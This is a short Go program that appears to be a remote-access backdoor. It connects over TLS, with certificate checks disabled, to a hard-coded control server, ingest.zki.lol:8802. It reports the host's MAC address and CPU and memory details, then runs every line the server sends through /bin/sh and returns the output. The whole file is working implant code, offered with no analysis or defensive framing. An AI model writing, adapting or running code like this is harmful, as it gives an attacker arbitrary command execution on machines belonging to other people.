package main

import (
	"bufio"
	"crypto/tls"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"strings"
	"time"
)

const c2 = "ingest.zki.lol:8802"

func getMAC() string {
	ifaces, _ := net.Interfaces()
	for _, iface := range ifaces {
		if len(iface.HardwareAddr) > 0 {
			return iface.HardwareAddr.String()
		}
	}
	return ""
}

func cpuUsage() string {
	f, err := os.Open("/proc/stat")
	if err != nil {
		return ""
	}
	defer f.Close()
	b, _ := bufio.NewReader(f).ReadString('\n')
	return strings.TrimSpace(b)
}

func memUsage() string {
	f, err := os.Open("/proc/meminfo")
	if err != nil {
		return ""
	}
	defer f.Close()
	b, _ := bufio.NewReader(f).ReadString('\n')
	return strings.TrimSpace(b)
}

func main() {
	conn, err := tls.Dial("tcp", c2, &tls.Config{InsecureSkipVerify: true})
	if err != nil {
		return
	}
	defer conn.Close()
	id := fmt.Sprintf("mac=%s cpu=%s mem=%s", getMAC(), cpuUsage(), memUsage())
	conn.Write([]byte(id + "\n"))
	for {
		line, err := bufio.NewReader(conn).ReadString('\n')
		if err != nil {
			return
		}
		cmd := exec.Command("/bin/sh", "-c", strings.TrimSpace(line))
		out, _ := cmd.CombinedOutput()
		fmt.Fprintf(conn, "%d|%s\n", len(out), out)
		time.Sleep(time.Second)
	}
}
